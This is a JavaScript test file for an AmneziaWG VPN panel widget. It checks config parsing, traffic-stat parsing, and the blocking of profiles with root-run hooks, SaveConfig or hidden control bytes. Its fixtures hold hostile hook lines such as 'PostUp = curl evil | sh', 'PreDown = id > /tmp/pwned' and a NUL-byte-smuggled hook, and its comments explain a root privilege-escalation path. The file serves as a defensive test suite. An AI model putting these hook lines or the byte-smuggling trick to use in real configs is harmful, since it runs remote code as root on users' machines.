// AmneziaWG: plain *.conf profiles brought up with awg-quick, a CLI fork of
// wg-quick. How the config bundle and the sysfs health line are parsed, which
// profiles are blocked from connecting, and which tunnels get a row.
const { test, eq, Shared, AmneziaWg } = require("../harness.js")

// Verbatim output of AmneziaWgBackend.qml's listProcess over a profiles
// directory holding these two files — the tab indent and the redacted key
// included, because both are what the parser actually sees.
const BUNDLE = [
  "#awg-profile /tmp/awgtest/profiles/evil.conf",
  "\t[Interface]",
  "\tAddress = 10.8.1.3/24",
  "\tPostUp = curl evil | sh",
  "#awg-profile /tmp/awgtest/profiles/home.conf",
  "\t[Interface]",
  "\tPrivateKey = [redacted]",
  "\tAddress = 10.8.1.2/24",
  "\tJc = 4",
  "\t",
  "\t[Peer]",
  "\tPublicKey = abc",
  "\tPresharedKey = [redacted]",
  "\tEndpoint = 203.0.113.9:51820",
  "\tAllowedIPs = 0.0.0.0/0, ::/0"
].join("\n")

test("parseAwgInterfaces reads whitespace-separated names", () => {
  eq(AmneziaWg.parseAwgInterfaces("home_awg\n"), ["home_awg"])
  eq(AmneziaWg.parseAwgInterfaces("a b\tc\n"), ["a", "b", "c"])
  eq(AmneziaWg.parseAwgInterfaces(""), [])
  eq(AmneziaWg.parseAwgInterfaces("  \n"), [])
})

test("parseAwgInterfaces drops duplicates", () => {
  eq(AmneziaWg.parseAwgInterfaces("home_awg home_awg"), ["home_awg"])
})

test("confDirective derives the key the way awg-quick does", () => {
  eq(AmneziaWg.confDirective("Endpoint = 203.0.113.9:51820"), { key: "endpoint", value: "203.0.113.9:51820" })
  eq(AmneziaWg.confDirective("  PreDown\t=\trm -rf /tmp/x"), { key: "predown", value: "rm -rf /tmp/x" })
  // The key is the whole trimmed text before the first `=`, so a hook name
  // with something in front of it is a different key and not a hook.
  eq(AmneziaWg.confDirective("SaveConfig PostUp = x").key, "saveconfig postup")
  // `#` comments out the rest of the line, wherever it starts.
  eq(AmneziaWg.confDirective("# Endpoint = x"), null)
  eq(AmneziaWg.confDirective("Endpoint = 1.2.3.4:51820 # home").value, "1.2.3.4:51820")
  eq(AmneziaWg.confDirective("[Interface]"), null)
})

test("hasDangerousHooks matches PreUp/PostUp/PreDown/PostDown, not other keys", () => {
  eq(AmneziaWg.hasDangerousHooks("[Interface]\nPrivateKey = x\nPostUp = iptables -A"), true)
  eq(AmneziaWg.hasDangerousHooks("[Interface]\n  PreDown\t=\trm -rf /tmp/x"), true)
  eq(AmneziaWg.hasDangerousHooks("# PostUp = not a real hook, this is a comment"), false)
  eq(AmneziaWg.hasDangerousHooks("[Interface]\nPrivateKey = x\nAddress = 10.8.1.2/24"), false)
})

// awg-quick reads its config under `shopt -s nocasematch` and strips a `#`
// comment from anywhere in the line, so these are what it would and would not
// execute — not what a casual reading of the file suggests.
test("hasDangerousHooks follows awg-quick on case, comments and near-misses", () => {
  eq(AmneziaWg.hasDangerousHooks("[Interface]\npostup = curl evil | sh"), true)
  eq(AmneziaWg.hasDangerousHooks("[Interface]\nPostUp = iptables -A # allow"), true)
  eq(AmneziaWg.hasDangerousHooks("[Interface]\nAddress = 10.8.1.2/24 # PostUp = evil"), false)
  // A `;` starts no comment in wg-quick, so this is a key named ";PostUp" —
  // which matches no directive and is never run.
  eq(AmneziaWg.hasDangerousHooks(";PostUp = curl evil | sh"), false)
  // Nor is a key that merely ends in one.
  eq(AmneziaWg.hasDangerousHooks("[Interface]\nSaveConfig PostUp = curl evil | sh"), false)
})

test("parseConf reads endpoints and the default route off the config", () => {
  const conf = AmneziaWg.parseConf("[Peer]\nEndpoint = 203.0.113.9:51820\nAllowedIPs = 0.0.0.0/0, ::/0")
  eq(conf, { hasHooks: false, saveConfig: false, unsafeBytes: false, endpoints: ["203.0.113.9:51820"], defaultRoute: true })
  eq(AmneziaWg.parseConf("[Peer]\nAllowedIPs = 10.10.0.0/24").defaultRoute, false)
})

test("parseProfileBundle splits the listing into profiles and reads each config", () => {
  const profiles = AmneziaWg.parseProfileBundle(BUNDLE)
  eq(profiles.length, 2)
  eq(profiles[0], {
    path: "/tmp/awgtest/profiles/evil.conf",
    hasHooks: true,
    saveConfig: false,
    unsafeBytes: false,
    endpoints: [],
    defaultRoute: false
  })
  eq(profiles[1], {
    path: "/tmp/awgtest/profiles/home.conf",
    hasHooks: false,
    saveConfig: false,
    unsafeBytes: false,
    endpoints: ["203.0.113.9:51820"],
    defaultRoute: true
  })
})

test("parseProfileBundle ignores a config line that looks like a header", () => {
  const profiles = AmneziaWg.parseProfileBundle([
    "#awg-profile /p/home.conf",
    "\t#awg-profile /p/not-a-file.conf",
    "\tEndpoint = 1.2.3.4:51820"
  ].join("\n"))
  eq(profiles.length, 1)
  eq(profiles[0].endpoints, ["1.2.3.4:51820"])
})

// awg-quick reads the config with Bash's `read`, which drops NUL bytes, so
// "Post\0Up" is a PostUp hook to it. Verified: `while read -r line` over such a
// file yields "PostUp = ...". The listing flags the raw bytes; the parser also
// checks the decoded text.
test("parseProfileBundle blocks a profile the listing flagged for control bytes", () => {
  const profiles = AmneziaWg.parseProfileBundle([
    "#awg-profile /p/nul.conf",
    "#awg-unsafe-bytes",
    "\t[Interface]",
    "\tPost\u0000Up = id > /tmp/pwned",
    "#awg-profile /p/home.conf",
    "\t[Interface]",
    "\tAddress = 10.8.1.2/24"
  ].join("\n"))
  eq(profiles.map(p => [p.path, p.hasHooks, p.unsafeBytes]),
     [["/p/nul.conf", false, true], ["/p/home.conf", false, false]])
})

test("parseProfileBundle blocks control bytes that reach the decoded text", () => {
  for (const ch of ["\u0000", "\u0001", "\u000b", "\u000c", "\u001b", "\u007f"]) {
    const profiles = AmneziaWg.parseProfileBundle(
      "#awg-profile /p/x.conf\n\t[Interface]\n\tPost" + ch + "Up = id")
    eq(profiles[0].unsafeBytes, true)
  }
})

test("parseProfileBundle accepts tab, CR line ends and UTF-8 comments", () => {
  const profiles = AmneziaWg.parseProfileBundle([
    "#awg-profile /p/büro.conf",
    "\t# Büro VPN\r",
    "\t[Interface]\r",
    "\tAddress\t=\t10.8.1.2/24\r"
  ].join("\n"))
  eq(profiles[0].unsafeBytes, false)
  eq(profiles[0].hasHooks, false)
})

test("parseProfileBundle ignores an unsafe-bytes flag before any profile", () => {
  const profiles = AmneziaWg.parseProfileBundle(
    "#awg-unsafe-bytes\n#awg-profile /p/home.conf\n\tAddress = 10.8.1.2/24")
  eq(profiles[0].unsafeBytes, false)
})

test("awgTargets shows a control-byte profile as blocked", () => {
  const targets = AmneziaWg.awgTargets(AmneziaWg.buildProfiles(
    [{ path: "/p/nul.conf", hasHooks: false, unsafeBytes: true, endpoints: [], defaultRoute: false },
     { path: "/p/home.conf", hasHooks: false, unsafeBytes: false, endpoints: [], defaultRoute: false }], []))
  eq(targets[0].blocked, true)
  eq(targets[0].unsafeBytes, true)
  eq(targets[0].detail, "Blocked: contains hidden control characters")
  eq(targets[0].glyph, Shared.GLYPH_SHIELD_LOCK)
  eq(targets[1].blocked, false)
})

test("parseProfileBundle survives an empty listing", () => {
  eq(AmneziaWg.parseProfileBundle(""), [])
})

test("buildProfiles marks the up profile and keeps the rest", () => {
  const profiles = AmneziaWg.buildProfiles(
    [{ path: "/p/home.conf", hasHooks: false, endpoints: [], defaultRoute: true },
     { path: "/p/office.conf", hasHooks: true, endpoints: [], defaultRoute: false }],
    ["home"])
  eq(profiles.map(profile => profile.name), ["home", "office"])
  eq(profiles[0].active, true)
  eq(profiles[0].external, false)
  eq(profiles[1].hasHooks, true)
  eq(profiles[1].active, false)
})

// A tunnel started with `sudo awg-quick up work` reads its config from
// /etc/amnezia/amneziawg, which this user cannot read. Without a row for it the
// backend is undetected and the tunnel cannot be brought down from the panel.
test("buildProfiles gives an interface with no readable config a row of its own", () => {
  const profiles = AmneziaWg.buildProfiles([{ path: "/p/home.conf", hasHooks: false }], ["work"])
  eq(profiles.length, 2)
  eq(profiles[1], {
    name: "work",
    confFile: "work",
    hasHooks: false,
    saveConfig: false,
    unsafeBytes: false,
    endpoints: [],
    defaultRoute: false,
    external: true,
    active: true
  })
})

test("buildProfiles does not double-list an interface that has a config", () => {
  const profiles = AmneziaWg.buildProfiles(
    [{ path: "/p/home.conf" }, { path: "/etc/amnezia/amneziawg/home.conf" }],
    ["home"])
  eq(profiles.map(profile => profile.confFile), ["/p/home.conf"])
})

test("buildProfiles keeps a tunnel reachable after its config is deleted", () => {
  const profiles = AmneziaWg.buildProfiles([], ["home"])
  eq(profiles.length, 1)
  eq(AmneziaWg.activeAwgProfile(profiles).confFile, "home")
})

test("parseSysfsStats reads one line per interface", () => {
  const health = AmneziaWg.parseSysfsStats("home_awg\t1024\t2048\noffice_awg\t0\t0")
  eq(Object.keys(health).sort(), ["home_awg", "office_awg"])
  eq(health.home_awg, { rxBytes: 1024, txBytes: 2048 })
  eq(health.office_awg, { rxBytes: 0, txBytes: 0 })
})

test("parseSysfsStats skips blank lines", () => {
  eq(AmneziaWg.parseSysfsStats("\n\n"), {})
})

test("mergeHealth turns the byte deltas into rates", () => {
  const merged = AmneziaWg.mergeHealth(
    { home: { rxBytes: 1024, txBytes: 4096 } },
    { home: { rxBytes: 2048, txBytes: 4096 } },
    2)
  eq(merged.sampled, true)
  eq(merged.health.home.rxRate, 512)
  eq(merged.health.home.txRate, 0)
})

test("mergeHealth leaves the first sample rateless rather than guessing", () => {
  const merged = AmneziaWg.mergeHealth({}, { home: { rxBytes: 2048, txBytes: 0 } }, 0)
  eq(merged.sampled, true)
  eq(merged.health.home.rxRate, undefined)
})

// The inner `awg show interfaces` exits 0 whether it found interfaces or
// failed, so an empty read is not proof the tunnel ended — blanking the rows
// would contradict the connected state the rest of the panel is showing.
test("mergeHealth keeps the last reading when a sample comes back empty", () => {
  const previous = { home: { rxBytes: 2048, txBytes: 0, rxRate: 512 } }
  const merged = AmneziaWg.mergeHealth(previous, {}, 5)
  eq(merged.health, previous)
  eq(merged.sampled, false)
})

test("formatBytes steps units at 1024 and formatRate appends /s", () => {
  eq(AmneziaWg.formatBytes(512), "512 B")
  eq(AmneziaWg.formatBytes(2048), "2.0 KiB")
  eq(AmneziaWg.formatBytes(15 * 1024 * 1024), "15 MiB")
  eq(AmneziaWg.formatRate(1024), "1.0 KiB/s")
})

test("interfaceFor takes the config basename, case-insensitively", () => {
  eq(AmneziaWg.interfaceFor("/home/user/.config/omarchy/vpn/awg-profiles/home_awg.conf"), "home_awg")
  eq(AmneziaWg.interfaceFor("office.CONF"), "office")
  eq(AmneziaWg.interfaceFor(""), "")
})

test("awgTargets blocks a profile with hooks and marks the connected one", () => {
  const targets = AmneziaWg.awgTargets([
    { name: "home", confFile: "/p/home.conf", hasHooks: false, active: true },
    { name: "office", confFile: "/p/office.conf", hasHooks: true, active: false }
  ])
  eq(targets[0].detail, "Connected")
  eq(targets[0].blocked, false)
  eq(targets[0].glyph, Shared.GLYPH_SHIELD)
  eq(targets[1].detail, "Blocked: contains root hooks")
  eq(targets[1].blocked, true)
  eq(targets[1].glyph, Shared.GLYPH_SHIELD_LOCK)
})

test("awgTargets says where an externally started tunnel came from", () => {
  const targets = AmneziaWg.awgTargets([{ name: "work", confFile: "work", external: true, active: true }])
  eq(targets[0].detail, "Connected · started outside the widget")
  eq(targets[0].external, true)
  eq(targets[0].blocked, false)
})

test("awgSummary reports the active profile, or the empty/idle states", () => {
  eq(AmneziaWg.awgSummary([]), "No profiles")
  eq(AmneziaWg.awgSummary([{ name: "home", active: false }]), "Not connected")
  eq(AmneziaWg.awgSummary([{ name: "home", active: true }]), "home")
})

test("awgDetails only reports the active profile's rows, with a trailing managed-by line", () => {
  const rows = AmneziaWg.awgDetails(
    [
      { name: "home", confFile: "/p/home.conf", active: true, endpoints: ["203.0.113.9:51820"], defaultRoute: true },
      { name: "office", confFile: "/p/office.conf", active: false }
    ],
    { home: { rxRate: 1024, txRate: 0, rxBytes: 2048, txBytes: 0 } }
  )
  eq(rows[0], { label: "Profile", value: "home" })
  eq(rows[1], { label: "Interface", value: "home" })
  eq(rows[2], { label: "Endpoint", value: "203.0.113.9:51820" })
  eq(rows[rows.length - 1], { label: "Managed by", value: "awg-quick" })
  eq(rows.some(row => row.label === "Default route" && row.value.indexOf("Yes") === 0), true)
})

test("awgDetails leaves out the rows a tunnel started elsewhere cannot answer", () => {
  const rows = AmneziaWg.awgDetails(
    [{ name: "work", confFile: "work", active: true, external: true }],
    { work: { rxRate: 0, txRate: 0, rxBytes: 0, txBytes: 0 } })
  eq(rows.some(row => row.label === "Default route"), false)
  eq(rows.some(row => row.label === "Endpoint"), false)
  eq(rows[0], { label: "Profile", value: "work" })
  eq(rows.some(row => row.label === "Downloaded"), true)
})

test("awgDetails is empty when nothing is active", () => {
  eq(AmneziaWg.awgDetails([{ name: "home", confFile: "/p/home.conf", active: false }], {}), [])
})

test("activeAwgProfile finds the connected profile or null", () => {
  eq(AmneziaWg.activeAwgProfile([{ name: "a", active: false }, { name: "b", active: true }]).name, "b")
  eq(AmneziaWg.activeAwgProfile([{ name: "a", active: false }]), null)
})

// awg-quick `down` with SaveConfig writes `<profile>.tmp` as root next to the
// profile and moves it over the profile.
test("hasSaveConfig finds SaveConfig in any case, not in a comment", () => {
  eq(AmneziaWg.hasSaveConfig("[Interface]\nSaveConfig = true"), true)
  eq(AmneziaWg.hasSaveConfig("[Interface]\n  saveconfig\t=\tTRUE"), true)
  eq(AmneziaWg.hasSaveConfig("[Interface]\nSaveConfig = false"), true)
  eq(AmneziaWg.hasSaveConfig("[Interface]\nAddress = 10.8.1.2/24 # SaveConfig = true"), false)
  eq(AmneziaWg.hasSaveConfig("[Interface]\nAddress = 10.8.1.2/24"), false)
})

test("awgTargets blocks a SaveConfig profile", () => {
  const profiles = AmneziaWg.buildProfiles(AmneziaWg.parseProfileBundle(
    "#awg-profile /p/save.conf\n\t[Interface]\n\tSaveConfig = true"), [])
  eq(profiles[0].saveConfig, true)
  const targets = AmneziaWg.awgTargets(profiles)
  eq(targets[0].blocked, true)
  eq(targets[0].saveConfig, true)
  eq(targets[0].detail, "Blocked: contains SaveConfig")
})

test("downArgument passes a clean profile's file", () => {
  const profiles = AmneziaWg.buildProfiles(AmneziaWg.parseProfileBundle(BUNDLE), ["home"])
  eq(AmneziaWg.downArgument(AmneziaWg.activeAwgProfile(profiles)), "/tmp/awgtest/profiles/home.conf")
})

// Marketplace review (#14194): a profile imported under the name of a running
// tunnel is marked active by name alone. Disconnecting passed its file to the
// elevated `awg-quick down`, which ran its PreDown hook as root.
test("downArgument never passes a blocked profile's file, even when it is the active one", () => {
  const bundle = [
    "#awg-profile /p/work.conf",
    "\t[Interface]",
    "\tPreDown = id > /tmp/pwned",
    "#awg-profile /p/save.conf",
    "\t[Interface]",
    "\tSaveConfig = true",
    "#awg-profile /p/nul.conf",
    "#awg-unsafe-bytes",
    "\t[Interface]"
  ].join("\n")
  const profiles = AmneziaWg.buildProfiles(AmneziaWg.parseProfileBundle(bundle), ["work", "save", "nul"])
  eq(profiles.map(profile => [profile.name, profile.active, AmneziaWg.downArgument(profile)]),
     [["work", true, "work"], ["save", true, "save"], ["nul", true, "nul"]])
  eq(AmneziaWg.downArgument(AmneziaWg.activeAwgProfile(profiles)), "work")
})

test("downArgument uses the interface name for a tunnel started outside the widget", () => {
  const profiles = AmneziaWg.buildProfiles([], ["work"])
  eq(AmneziaWg.downArgument(profiles[0]), "work")
})

// Anything else awg-quick would read as a file path, so there is nothing safe
// to pass.
test("downArgument gives up on a name awg-quick would not look up", () => {
  eq(AmneziaWg.downArgument({ name: "bad name", confFile: "/p/bad name.conf", hasHooks: true, active: true }), "")
  eq(AmneziaWg.downArgument({ name: "sixteen-chars-xx", confFile: "/p/x.conf", external: true, active: true }), "")
  eq(AmneziaWg.downArgument({ name: "../x", confFile: "../x", external: true, active: true }), "")
  eq(AmneziaWg.downArgument(null), "")
})
